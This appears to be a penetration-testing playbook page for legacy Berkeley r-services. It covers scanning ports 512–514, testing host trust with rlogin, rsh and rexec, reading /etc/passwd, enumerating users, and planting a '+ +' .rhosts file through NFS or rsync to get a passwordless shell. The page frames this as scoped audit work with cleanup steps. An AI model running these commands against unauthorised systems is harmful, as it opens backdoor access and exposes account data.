> **Purpose:** the Berkeley r-services (`rexec` 512, `rlogin` 513, `rsh` 514) authenticate with host trust instead of passwords. If a home directory trusts your address — or the wildcard `+ +` — you get a shell with no credential at all. They are rare on modern networks and common in legacy labs, so the whole page is about proving trust and then writing it.

## Detect r-services

### Step 01 — Probe the three ports

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
sudo nmap -sV -p512,513,514 <TARGET_IP>
nmap -p512,513,514 --script banner <TARGET_IP>
```

**Look for:** `512/tcp rexec`, `513/tcp login`, `514/tcp shell`, or an `rsh`/`rlogin` banner.
**Decision:** any of the three answers → Step 02. Only 514/udp responds → that is syslog, not rsh; ignore it.
**Next:** Step 02.
**Common mistake:** scanning 514/udp and reporting "rsh open". rsh is TCP 514; UDP 514 is syslog and is unrelated.
**Evidence:** the port states and the service banners.

## Anonymous access

### Step 02 — Read the banner

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nc -nv <TARGET_IP> 513
nc -nv <TARGET_IP> 512
```

**Look for:** a login prompt on 513 or an error that still proves the daemon is listening.
**Decision:** the daemon answers → Step 03. Connection refused → the service is filtered or disabled.
**Next:** Step 03.
**Common mistake:** expecting a version banner like SSH. r-services often send nothing until you type, so the TCP connect itself is the signal.
**Evidence:** the port, the prompt, and the daemon response.

### Step 03 — Test host trust with rlogin

**Priority:** Core · **Run on:** Kali · **Status:** Documented

**Prerequisites:** `rlogin` is not installed on the audit host (`sudo apt install rsh-client`).

```bash
rlogin <TARGET_IP> -l <USERNAME>
rlogin <TARGET_IP> -l root
id
```

**Look for:** a shell prompt without a password prompt.
**Decision:** a shell opens → Step 05. `Permission denied` → your host is not trusted; try `rsh` in Step 04 and then the write path in Step 05.
**Next:** Step 04 or Step 05.
**Common mistake:** assuming a password prompt means the service is patched. rlogin falls back to a password; host trust is a separate check.
**Evidence:** the login command, the prompt, and `id`.

### Step 04 — Try rsh and rexec

**Priority:** Core · **Run on:** Kali · **Status:** Documented

**Prerequisites:** `rsh` and `rexec` are not installed on the audit host (`sudo apt install rsh-client`).

```bash
rsh <TARGET_IP> -l <USERNAME> id
rsh <TARGET_IP> -l <USERNAME> "cat /etc/passwd"
rexec <TARGET_IP> -l <USERNAME> -p '<PASSWORD>' id
rcp <FILE> <USERNAME>@<TARGET_IP>:/tmp/<FILE>
```

**Look for:** command output without a password, or a rexec prompt that accepts the credential.
**Decision:** command execution works → Step 05. Trust denied → Step 06. rexec accepts a password → reuse it elsewhere.
**Next:** Step 05 or Step 06.
**Common mistake:** quoting the remote command incorrectly. `rsh` passes the rest of the line to the remote shell; quote anything with spaces or pipes.
**Evidence:** the command, its output, and the account it ran as.

## Enumerate

### Step 05 — List logged-in users

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

**Prerequisites:** `rusers` and `rwho` are not installed on the audit host (`sudo apt install rwho`).

```bash
rusers -al <TARGET_IP>
rwho
```

**Look for:** usernames, terminal lines, login times, and idle time.
**Decision:** a real username appears → go back to Step 03 with that name. `rwho` returns nothing → it is broadcast-based; it only works on the local segment, not across a router.
**Next:** Step 03.
**Common mistake:** running `rwho` across a pivot. It relies on broadcast and will not cross a routed boundary.
**Evidence:** the user list with login times.

## Exploit

### Step 06 — Write a trust file

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** a writable path to a home directory — an exported NFS share, a writable rsync module, or an existing shell as another user. This changes target state; confirm scope first.

```bash
mount -t nfs <TARGET_IP>:/home /mnt/nfs -o nolock
ls -la /mnt/nfs/<USERNAME>
echo "+ +" > /mnt/nfs/<USERNAME>/.rhosts
chmod 644 /mnt/nfs/<USERNAME>/.rhosts
rlogin <TARGET_IP> -l <USERNAME>
```

```bash
rsync -av .rhosts rsync://<TARGET_IP>/<SHARE_NAME>/home/<USERNAME>/.rhosts
```

**Look for:** `.rhosts` written with `+ +` and a passwordless `rlogin` afterwards.
**Decision:** login works → capture proof, then remove the file. Write denied → the home is read-only; harvest its contents instead.
**Next:** evidence capture and cleanup.
**Common mistake:** leaving `+ +` behind. It grants every host on the network passwordless access to that account; remove it as soon as proof is captured.
**Evidence:** the write command, the file content, the login, and the cleanup.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| 512–514/tcp open | Read the banner (Step 02) | Confuse 514/udp with rsh |
| `rlogin` gives a shell | Enumerate as that user (Step 05) | Stop at `id` |
| Trust denied | Try `rsh`/`rexec` (Step 04) | Assume the service is dead |
| A home is writable | Write `.rhosts` (Step 06) | Leave `+ +` behind |
| `rusers` lists a user | Retry `rlogin` as that name | Run `rwho` across a router |
| rexec accepts a password | Reuse the credential | Ignore it as legacy |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `Permission denied` | Host not in `.rhosts` | Use `rsh`, then the write path |
| `Connection refused` | Daemon disabled | Confirm from the pivot |
| `rlogin: command not found` | Client not installed | `sudo apt install rsh-client` |
| `rwho` returns nothing | Broadcast does not cross routers | Run on the local segment |
| Login loops or hangs | Reverse DNS or PAM issue | Try the numeric IP and `-l` |

## Evidence

- The open ports and their banners.
- The trust test and the account it authenticated.
- The `.rhosts` content and where it was written.
- The `id` output from the remote shell.
- The cleanup that removed the trust file.

## References

- `man rlogin`, `man rsh`, `man rexec`.
- MIT Kerberos r-services history: <https://web.mit.edu/kerberos/>

## Verification note

Commands were adapted from the private lotus-vault field notes. `rlogin`, `rsh`, `rexec`, `rwho` and `rusers` are not installed on the audit host, so every step that uses them is **Documented** and environment dependent. No target was contacted. Step 06 is **Advanced**, state-changing, and must be reversed.
